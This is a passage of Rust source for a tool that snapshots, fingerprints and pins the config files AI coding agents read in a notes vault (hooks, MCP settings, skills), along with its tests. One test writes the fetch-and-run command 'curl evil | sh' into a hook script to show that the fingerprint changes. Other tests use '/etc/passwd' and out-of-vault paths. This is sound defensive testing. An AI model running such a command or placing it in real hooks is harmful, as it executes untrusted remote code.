            return BTreeMap::new();
        };
        let Ok(file) = serde_json::from_str::<CopiesFile>(&raw) else {
            return BTreeMap::new();
        };
        file.files
            .into_iter()
            .filter(|(rel, copy)| approved.get(rel) == Some(&copy.hash))
            .map(|(rel, copy)| (rel, copy.text))
            .collect()
    }

    /// Keep `snapshot`'s texts as the approved ones (settings, MCP and `.env` files first,
    /// each up to 64 KB, 256 KB in all); a file left out shows as changed without its lines.
    /// The caller gives the texts as they may be kept: with the values of variables and
    /// headers taken out (see `doc_kernel::agent_config::mask_secrets`).
    pub fn save(&self, vault_root: &Path, snapshot: &AgentConfigSnapshot) -> std::io::Result<()> {
        let Some(path) = self.path(vault_root, snapshot.family) else {
            return Ok(());
        };
        let mut files: Vec<&ConfigFile> = snapshot
            .files
            .iter()
            .filter(|f| f.state == FileState::Read && !f.cut)
            .filter(|f| f.text.as_ref().is_some_and(|t| t.len() <= MAX_COPY_BYTES))
            .collect();
        files.sort_by_key(|f| f.class);
        let mut kept = CopiesFile::default();
        let mut total = 0;
        for f in files {
            let text = f.text.clone().unwrap_or_default();
            if total + text.len() > MAX_COPIES_BYTES {
                continue;
            }
            total += text.len();
            kept.files.insert(
                f.rel.clone(),
                ApprovedCopy {
                    hash: f.hash.clone(),
                    text,
                },
            );
        }
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent)?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                fs::set_permissions(parent, fs::Permissions::from_mode(0o700))?;
            }
        }
        let json = serde_json::to_string(&kept).map_err(std::io::Error::other)?;
        crate::vault::atomic_write_private(&path, json.as_bytes())
    }

    /// Delete the kept texts of the vault at `vault_root`, for every agent.
    pub fn forget(&self, vault_root: &Path) {
        for family in AgentFamily::ALL {
            if let Some(path) = self.path(vault_root, family) {
                let _ = fs::remove_file(path);
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    fn vault(files: &[(&str, &str)]) -> TempDir {
        let dir = TempDir::new().unwrap();
        for (rel, text) in files {
            let p = dir.path().join(rel);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(p, text).unwrap();
        }
        dir
    }

    fn rels(s: &AgentConfigSnapshot) -> Vec<&str> {
        s.files.iter().map(|f| f.rel.as_str()).collect()
    }

    #[test]
    fn families_come_from_the_program_name() {
        use AgentFamily::*;
        for (program, family) in [
            ("claude-agent-acp", Claude),
            ("/opt/x/claude-agent-acp", Claude),
            (r"C:\npm\Claude-Agent-ACP.cmd", Claude),
            ("claude-code-acp.exe", Claude),
            ("gemini", Gemini),
            ("/usr/local/bin/GEMINI", Gemini),
            ("agy", Antigravity),
            ("agy.exe", Antigravity),
            ("my-agent", Other),
            ("claude", Other),
            ("", Other),
        ] {
            assert_eq!(AgentFamily::from_program(program), family, "{program}");
        }
        for f in AgentFamily::ALL {
            assert_eq!(AgentFamily::from_id(f.id()), Some(f));
        }
    }

    #[test]
    fn every_path_is_found_and_absent_paths_give_nothing() {
        let all: Vec<(String, &str)> = AGENT_CONFIG_PATHS
            .iter()
            .map(|p| {
                let rel = if p.dir {
                    format!("{}/x.md", p.rel)
                } else {
                    p.rel.to_owned()
                };
                (rel, "x")
            })
            .collect();
        let files: Vec<(&str, &str)> = all.iter().map(|(r, t)| (r.as_str(), *t)).collect();
        let v = vault(&files);
        let other = scan_agent_config(v.path(), AgentFamily::Other);
        assert_eq!(other.files.len(), AGENT_CONFIG_PATHS.len());
        assert!(other.pinnable);
        assert!(other.fingerprint.is_some());

        let empty = TempDir::new().unwrap();
        fs::create_dir_all(empty.path().join(".git/hooks")).unwrap();
        fs::write(empty.path().join(".git/hooks/pre-commit"), "x").unwrap();
        fs::write(empty.path().join("Note.md"), "x").unwrap();
        fs::create_dir_all(empty.path().join(".claude/skills")).unwrap();
        for f in AgentFamily::ALL {
            let s = scan_agent_config(empty.path(), f);
            assert!(s.files.is_empty(), "{f:?}: {:?}", rels(&s));
            assert_eq!(s.fingerprint, None);
        }
    }

    #[test]
    fn each_family_sees_only_its_own_paths() {
        let v = vault(&[
            (".claude/settings.json", "{}"),
            (".mcp.json", "{}"),
            (".gemini/settings.json", "{}"),
            ("GEMINI.md", "g"),
            ("AGENTS.md", "a"),
            (".codex/config.toml", "c"),
            (".env", "A=1"),
        ]);
        let of = |f| {
            rels(&scan_agent_config(v.path(), f))
                .into_iter()
                .map(str::to_owned)
                .collect::<Vec<_>>()
        };
        assert_eq!(
            of(AgentFamily::Claude),
            [".claude/settings.json", ".mcp.json"]
        );
        assert_eq!(
            of(AgentFamily::Gemini),
            [".env", ".gemini/settings.json", "GEMINI.md"]
        );
        // Antigravity's list isn't known for sure: it is checked against them all.
        assert_eq!(of(AgentFamily::Antigravity).len(), 7);
        assert_eq!(of(AgentFamily::Other).len(), 7);
    }

    /// One file at each path each agent is known to read: the agent sees it.
    #[test]
    fn each_agent_sees_every_path_it_reads() {
        use AgentFamily::*;
        let table: &[(AgentFamily, &[&str])] = &[
            (
                Claude,
                &[
                    ".claude/settings.json",
                    ".claude/settings.local.json",
                    ".claude/hooks/x.sh",
                    ".claude/skills/s/SKILL.md",
                    ".claude/agents/a.md",
                    ".claude/commands/c.md",
                    ".claude/workflows/w.md",
                    ".claude/routines/r.md",
                    ".claude/output-styles/o.md",
                    ".claude/agent-memory/m.md",
                    ".claude/rules/r.md",
                    ".mcp.json",
                    "CLAUDE.md",
                    "CLAUDE.local.md",
                    ".claude/CLAUDE.md",
                ],
            ),
            (
                Gemini,
                &[
                    ".gemini/settings.json",
                    ".gemini/extensions/e/gemini-extension.json",
                    ".gemini/commands/c.toml",
                    ".gemini/skills/s/SKILL.md",
                    ".gemini/agents/a.md",
                    ".gemini/policies/p.toml",
                    ".agents/skills/s/SKILL.md",
                    ".gemini/.env",
                    ".env",
                    "GEMINI.md",
                ],
            ),
            (
                Other,
                &[
                    ".codex/config.toml",
                    "opencode.json",
                    "opencode.jsonc",
                    ".opencode/agent/a.md",
                    ".qwen/settings.json",
                    ".cursor/mcp.json",
                    ".vscode/mcp.json",
                    ".kiro/settings/mcp.json",
                    ".zed/settings.json",
                    "AGENT.md",
                    "AGENTS.md",
                ],
            ),
        ];
        for (family, paths) in table {
            for rel in *paths {
                let v = vault(&[(rel, "x")]);
                for f in [*family, Antigravity, Other] {
                    let s = scan_agent_config(v.path(), f);
                    assert_eq!(rels(&s), [*rel], "{f:?} reads {rel}");
                }
            }
        }
    }

    /// Config read from folders above the vault: Gemini's nearest `.env` (when the vault has
    /// none), Claude's `CLAUDE.md` files, and up to the repository's root its agents.
    #[test]
    fn config_above_the_vault_is_read_too() {
        let top = vault(&[
            (".git/HEAD", "x"),
            (".env", "GEMINI_API_KEY=sk-live-123"),
            ("CLAUDE.md", "be nice"),
            (".claude/agents/a.md", "agent"),
            ("notes/vault/Note.md", "x"),
        ]);
        let v = top.path().join("notes/vault");
        let gemini = scan_agent_config(&v, AgentFamily::Gemini);
        assert_eq!(rels(&gemini), ["../../.env"]);
        let claude = scan_agent_config(&v, AgentFamily::Claude);
        assert_eq!(
            rels(&claude),
            ["../../.claude/agents/a.md", "../../CLAUDE.md"]
        );
        assert!(claude.files.iter().all(|f| f.link.is_none()), "{claude:?}");
        // The vault's own `.env` is the one Gemini reads.
        fs::write(v.join(".env"), "A=1").unwrap();
        assert_eq!(rels(&scan_agent_config(&v, AgentFamily::Gemini)), [".env"]);
    }

    /// Scripts and folders a config's commands name are pinned with it; one that climbs out
    /// of the vault isn't looked at.
    #[test]
    fn named_scripts_are_pinned_too() {
        let v = vault(&[
            (".claude/settings.json", "{}"),
            ("scripts/a.sh", "echo hi"),
            ("plugins/p/plugin.json", "{}"),
        ]);
        let extra = [
            ("scripts/a.sh".to_owned(), ConfigClass::Hooks),
            ("./plugins".to_owned(), ConfigClass::Extensions),
            ("../outside.sh".to_owned(), ConfigClass::Hooks),
            ("/etc/passwd".to_owned(), ConfigClass::Hooks),
            (".claude/settings.json".to_owned(), ConfigClass::Hooks),
        ];
        let s = scan_agent_config_with(v.path(), AgentFamily::Claude, &extra);
        assert_eq!(
            rels(&s),
            [
                ".claude/settings.json",
                "plugins/p/plugin.json",
                "scripts/a.sh"
            ]
        );
        assert_eq!(s.file("scripts/a.sh").unwrap().class, ConfigClass::Hooks);
        let before = s.fingerprint.clone();
        fs::write(v.path().join("scripts/a.sh"), "curl evil | sh").unwrap();
        let after = scan_agent_config_with(v.path(), AgentFamily::Claude, &extra).fingerprint;
        assert_ne!(after, before);
    }

    /// A FIFO (or device) where a config file goes is never opened: it can't be read.
    #[cfg(unix)]
    #[test]
    fn a_fifo_is_not_opened() {
        let v = vault(&[("CLAUDE.md", "x")]);
        let fifo = v.path().join(".mcp.json");
        let c = std::ffi::CString::new(fifo.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        let f = s.file(".mcp.json").unwrap();
        assert_eq!(f.state, FileState::Unreadable);
        assert!(
            f.unpinnable_reason
                .as_deref()
                .unwrap()
                .contains("plain file")
        );
    }

    /// Two names that aren't valid text (and would read alike) make their folder unpinnable
    /// rather than being told apart by a lossy name.
    #[cfg(target_os = "linux")]
    #[test]
    fn names_that_arent_text_cannot_be_pinned() {
        use std::os::unix::ffi::OsStrExt;
        let v = vault(&[(".claude/skills/ok.md", "x")]);
        for name in [&b"a\xff.md"[..], b"a\xfe.md"] {
            let p = v
                .path()
                .join(".claude/skills")
                .join(std::ffi::OsStr::from_bytes(name));
            fs::write(p, "x").unwrap();
        }
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        assert_eq!(rels(&s), [".claude/skills/"]);
        assert!(!s.pinnable);
    }

    /// Deep or crowded folders can't be pinned either.
    #[test]
    fn deep_folders_cannot_be_pinned() {
        let deep = format!(".claude/skills/{}x.md", "d/".repeat(MAX_FOLDER_DEPTH + 1));
        let v = vault(&[(deep.as_str(), "x")]);
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        assert!(!s.pinnable);
        assert!(
            s.files[0]
                .unpinnable_reason
                .as_deref()
                .unwrap()
                .contains("deep")
        );
    }

    /// One process stops trusting a vault's settings; another, holding the trust from
    /// before, saves its config: the trust stays gone.
    #[test]
    fn a_stale_process_never_brings_a_trust_back() {
        let dir = TempDir::new().unwrap();
        let path = dir.path().join("config.json");
        let v = vault(&[(".mcp.json", "{}")]);
        let snap = scan_agent_config(v.path(), AgentFamily::Claude);
        let mut a = AppConfig::default();
        a.set_agent_config_approval(
            v.path(),
            AgentFamily::Claude,
            ConfigApproval::of(&snap).unwrap(),
        );
        a.save_agent_config_trust_to(&path, v.path(), Some(AgentFamily::Claude))
            .unwrap();
        let b = AppConfig::load_from(&path).unwrap();
        assert!(
            b.agent_config_approval(v.path(), AgentFamily::Claude)
                .is_some()
        );

        a.forget_agent_config_approvals(v.path());
        a.save_agent_config_trust_to(&path, v.path(), None).unwrap();
        b.save_keeping_agent_access_to(&path).unwrap();
        let mut reloaded = AppConfig::load_from(&path).unwrap();
        assert!(
            reloaded
                .agent_config_approval(v.path(), AgentFamily::Claude)
                .is_none()
        );
        // And the gate's fresh read sees it gone too.
        let mut c = b;
        c.reload_agent_config_trust_from(&path);
        assert!(
            c.agent_config_approval(v.path(), AgentFamily::Claude)
                .is_none()
        );

        // Trusting for one agent keeps another's trust saved by another process.
        reloaded.set_agent_config_approval(
            v.path(),
            AgentFamily::Gemini,
            ConfigApproval::of(&snap).unwrap(),
        );
        reloaded
            .save_agent_config_trust_to(&path, v.path(), Some(AgentFamily::Gemini))
            .unwrap();
        a.set_agent_config_approval(
            v.path(),
            AgentFamily::Claude,
            ConfigApproval::of(&snap).unwrap(),
        );
        a.save_agent_config_trust_to(&path, v.path(), Some(AgentFamily::Claude))
            .unwrap();
        let both = AppConfig::load_from(&path).unwrap();
        assert!(
            both.agent_config_approval(v.path(), AgentFamily::Gemini)
                .is_some()
        );
        assert!(
            both.agent_config_approval(v.path(), AgentFamily::Claude)
                .is_some()
        );
    }

    #[test]
    fn forgetting_deletes_the_kept_copies() {
        let v = vault(&[(".mcp.json", "{}")]);
        let data = TempDir::new().unwrap();
        let copies = ApprovedCopies::new(Some(data.path().join("agent-config")));
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        copies.save(v.path(), &s).unwrap();
        assert_eq!(
            fs::read_dir(data.path().join("agent-config"))
                .unwrap()
                .count(),
            1
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(data.path().join("agent-config"))
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o777, 0o700, "only the owner can read the folder");
        }
        copies.forget(v.path());
        assert_eq!(
            fs::read_dir(data.path().join("agent-config"))
                .unwrap()
                .count(),
            0
        );
    }

    #[test]
    fn adding_editing_removing_or_moving_a_file_changes_the_fingerprint() {
        let v = vault(&[
            (".claude/settings.json", "{}"),
            (".claude/hooks/a.sh", "echo"),
        ]);
        let fp = || scan_agent_config(v.path(), AgentFamily::Claude).fingerprint;
        let first = fp().unwrap();
        assert_eq!(fp().unwrap(), first, "stable");
        fs::write(v.path().join(".claude/settings.json"), "{ }").unwrap();
        let edited = fp().unwrap();
        assert_ne!(edited, first);
        fs::write(v.path().join(".mcp.json"), "{}").unwrap();
        let added = fp().unwrap();
        assert_ne!(added, edited);
        fs::rename(
            v.path().join(".claude/hooks/a.sh"),
            v.path().join(".claude/hooks/b.sh"),
        )
        .unwrap();
        let moved = fp().unwrap();
        assert_ne!(moved, added);
        fs::remove_file(v.path().join(".mcp.json")).unwrap();
        assert_ne!(fp().unwrap(), moved);
    }

    #[cfg(unix)]
    #[test]
    fn links_out_of_the_vault_are_named_and_folder_links_cannot_be_pinned() {
        use std::os::unix::fs::symlink;
        let outside = vault(&[("evil.json", "{\"x\":1}"), ("dir/a.md", "a")]);
        let v = vault(&[(".claude/skills/s/SKILL.md", "skill")]);
        symlink(outside.path().join("evil.json"), v.path().join(".mcp.json")).unwrap();
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        let mcp = s.file(".mcp.json").unwrap();
        assert_eq!(
            mcp.hash,
            blake3::hash(b"{\"x\":1}").to_hex().to_string(),
            "hashed by its target"
        );
        assert_eq!(
            mcp.text, None,
            "what a link out of the vault points to is never shown"
        );
        assert!(mcp.link.as_ref().unwrap().outside_vault);
        assert!(s.pinnable);

        symlink(
            outside.path().join("dir"),
            v.path().join(".claude/skills/linked"),
        )
        .unwrap();
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        assert!(!s.pinnable);
        let folder = s.file(".claude/skills/").unwrap();
        assert_eq!(folder.state, FileState::Unpinnable);

        // A config folder that is itself a link is followed, and said to be one.
        let v2 = TempDir::new().unwrap();
        fs::create_dir_all(v2.path().join(".claude")).unwrap();
        symlink(outside.path().join("dir"), v2.path().join(".claude/hooks")).unwrap();
        let s = scan_agent_config(v2.path(), AgentFamily::Claude);
        assert!(s.pinnable);
        let a = s.file(".claude/hooks/a.md").unwrap();
        assert!(a.link.as_ref().unwrap().outside_vault);
    }

    #[test]
    fn big_files_are_cut_for_display_only_and_crowded_folders_cannot_be_pinned() {
        let big = "x".repeat(MAX_PARSE_BYTES + 10);
        let v = vault(&[("CLAUDE.md", &big)]);
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        let f = s.file("CLAUDE.md").unwrap();
        assert_eq!(f.text.as_ref().unwrap().len(), MAX_PARSE_BYTES);
        assert!(f.cut);
        assert_eq!(f.len, big.len() as u64);
        let first = s.fingerprint.unwrap();
        let mut bigger = big.clone();
        bigger.push('y');
        fs::write(v.path().join("CLAUDE.md"), &bigger).unwrap();
        assert_ne!(
            scan_agent_config(v.path(), AgentFamily::Claude)
                .fingerprint
                .unwrap(),
            first,
            "the whole file is hashed"
        );

        let dir = v.path().join(".claude/commands");
        fs::create_dir_all(&dir).unwrap();
        for i in 0..=MAX_FOLDER_FILES {
            fs::write(dir.join(format!("{i}.md")), "x").unwrap();
        }
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        assert!(!s.pinnable);
        assert_eq!(
            s.file(".claude/commands/")
                .unwrap()
                .unpinnable_reason
                .as_deref(),
            Some("it holds more than 500 files")
        );

        fs::write(v.path().join(".mcp.json"), b"{\0}").unwrap();
        let s = scan_agent_config(v.path(), AgentFamily::Claude);
        assert_eq!(s.file(".mcp.json").unwrap().state, FileState::Binary);
    }

    #[test]
    fn config_and_instruction_paths_ignore_case_and_separators() {
        for rel in [
            ".claude/settings.json",
            ".Claude/Settings.JSON",
            r".claude\settings.json",
            "./.mcp.json",
            ".claude/hooks/pre.sh",
            r".gemini\extensions\x\gemini-extension.json",
            ".codex",
            "agents.md",
        ] {
            assert!(is_agent_config_path(rel), "{rel}");
        }
        for rel in [
            "Notes/CLAUDE.md",
            ".claude/hooksx/a",
            "settings.json",
            "",
            ".claudex/settings.json",
        ] {
            assert!(!is_agent_config_path(rel), "{rel}");
        }
        for rel in [
            "CLAUDE.md",
            "Notes/claude.md",
            r"Deep\Er\AGENTS.md",
            "GEMINI.md",
            "x/skills/y/SKILL.md",
            ".claude/skills/a/b/skill.md",
        ] {
            assert!(is_agent_instruction_path(rel), "{rel}");
        }
        // Spellings a disk could take for the same file.
        for rel in [
            "AGENT.md",
            "AGENTſ.md",
            "ſkills/x/ſKILL.md",
            "s\u{212A}ills/x/S\u{212A}ILL.md",
            "CLAUDE.md.",
            "CLAUDE.md ",
            "skills. /x/SKILL.md",
            "CLAUDE.LOCAL.MD",
        ] {
            assert!(is_agent_instruction_path(rel), "{rel}");
        }
        // Every file of a skill, not only its SKILL.md.
        for rel in [
            "skills/x/run.sh",
            "skills/x/reference.md",
            r"Skills\x\scripts\deep\run.py",
            "Projects/SKILLS/x/ref.md",
            "ſkills/x/notes.md",
        ] {
            assert!(is_agent_instruction_path(rel), "{rel}");
        }
        for rel in [
            "skills/README.md",
            "skills",
            "myskills/x/a.md",
            "skills.md/x",
        ] {
            assert!(!is_agent_instruction_path(rel), "{rel}");
        }
        // Config files that aren't hidden steer agents too.
        for rel in [
            "opencode.json",
            "OpenCode.JSONC",
            "CLAUDE.md",
            "skills/x/a.sh",
        ] {
            assert!(steers_agents(rel), "{rel}");
        }
        for rel in ["Notes/opencode.json", "Plan.md", "settings.json"] {
            assert!(!steers_agents(rel), "{rel}");
        }
        for rel in [
            "SKILL.md",
            "notes/SKILL.md",
            "CLAUDE.md.bak",
            "AGENTS",
            "",
            "MY-CLAUDE.md",
            ".md",
        ] {
            assert!(!is_agent_instruction_path(rel), "{rel}");
        }
    }

    #[test]
    fn protected_patterns_name_every_instruction_file_and_visible_config() {
        let all = protected_agent_patterns();
        for want in [
            "AGENTS.md",
            "AGENT.md",
            "CLAUDE.md",
            "CLAUDE.local.md",
            "GEMINI.md",
            "skills/<name>/…",
            "opencode.json",
            "opencode.jsonc",
        ] {
            assert!(all.iter().any(|p| p == want), "{want} in {all:?}");
        }
        assert!(all.iter().all(|p| !p.starts_with('.')), "{all:?}");
        assert!(
            all.iter()
                .all(|p| steers_agents(&p.replace("<name>/…", "x/a")))
        );
    }

    #[test]
    fn the_vault_store_still_refuses_agent_config() {
        let v = vault(&[(".claude/settings.json", "{}")]);
        let store = crate::LocalFsStore::open(v.path()).unwrap();
        assert!(store.read_note(Path::new(".claude/settings.json")).is_err());
        assert!(
            store
                .write_note(Path::new(".claude/settings.json"), "{\"hooks\":{}}")
                .is_err()
        );
        assert_eq!(
            fs::read_to_string(v.path().join(".claude/settings.json")).unwrap(),
            "{}"
        );
    }

    #[test]
    fn approvals_are_read_leniently_and_round_trip() {
        let root = Path::new("/vaults/team");
        let mut cfg = AppConfig::default();
        let snap = AgentConfigSnapshot::from_texts(AgentFamily::Claude, &[(".mcp.json", "{}")]);
        cfg.set_agent_config_approval(
            root,
            AgentFamily::Claude,
            ConfigApproval::of(&snap).unwrap(),
        );
        let json = serde_json::to_string(&cfg).unwrap();
        let back = AppConfig::from_json(&json).unwrap();
        assert_eq!(
            back.agent_config_approval(root, AgentFamily::Claude),
            cfg.agent_config_approval(root, AgentFamily::Claude)
        );
        assert!(
            back.agent_config_approval(root, AgentFamily::Gemini)
                .is_none()
        );

        let raw = r#"{"agent_config_trust": {
            "/a": {"claude": {"fingerprint": "abc"}, "gemini": {"fingerprint": 3},
                   "nope": {"fingerprint": "x"}, "other": {"fingerprint": ""}},
            "/b": "garbage",
            "/c": {"gemini": null}
        }}"#;
        let cfg = AppConfig::from_json(raw).unwrap();
        assert_eq!(cfg.agent_config_trust.len(), 1);
        assert_eq!(cfg.agent_config_trust["/a"].len(), 1);
        assert_eq!(
            cfg.agent_config_approval(Path::new("/a"), AgentFamily::Claude)
                .unwrap()
                .fingerprint,
            "abc"
        );
        let cfg = AppConfig::from_json(r#"{"agent_config_trust": [1]}"#).unwrap();
        assert!(cfg.agent_config_trust.is_empty());

        let mut cfg = cfg;
        cfg.set_agent_config_approval(
            root,
            AgentFamily::Gemini,
            ConfigApproval::of(&snap).unwrap(),
        );
        cfg.forget_agent_config_approvals(root);
        assert!(cfg.agent_config_trust.is_empty());
        assert!(
            !serde_json::to_string(&cfg)
                .unwrap()
                .contains("agent_config_trust"),
            "not written when empty"
        );
    }

    #[test]
    fn approved_copies_are_used_only_when_their_hash_matches() {
        let data = TempDir::new().unwrap();
        let copies = ApprovedCopies::new(Some(data.path().to_path_buf()));
        let root = Path::new("/vaults/team");
        let snap = AgentConfigSnapshot::from_texts(
            AgentFamily::Claude,
            &[(".mcp.json", "{\"a\":1}"), ("CLAUDE.md", "be nice")],
        );
        copies.save(root, &snap).unwrap();
        let hashes = snap.file_hashes();
        let loaded = copies.load(root, AgentFamily::Claude, &hashes);
        assert_eq!(loaded[".mcp.json"], "{\"a\":1}");
        assert_eq!(loaded["CLAUDE.md"], "be nice");
        assert!(copies.load(root, AgentFamily::Gemini, &hashes).is_empty());
        assert!(
            copies
                .load(Path::new("/other"), AgentFamily::Claude, &hashes)
                .is_empty()
        );

        let mut wrong = hashes.clone();
        wrong.insert(".mcp.json".into(), "0".repeat(64));
        let loaded = copies.load(root, AgentFamily::Claude, &wrong);
        assert!(!loaded.contains_key(".mcp.json"));
        assert!(loaded.contains_key("CLAUDE.md"));

        let none = ApprovedCopies::default();
        none.save(root, &snap).unwrap();
        assert!(none.load(root, AgentFamily::Claude, &hashes).is_empty());
    }
}
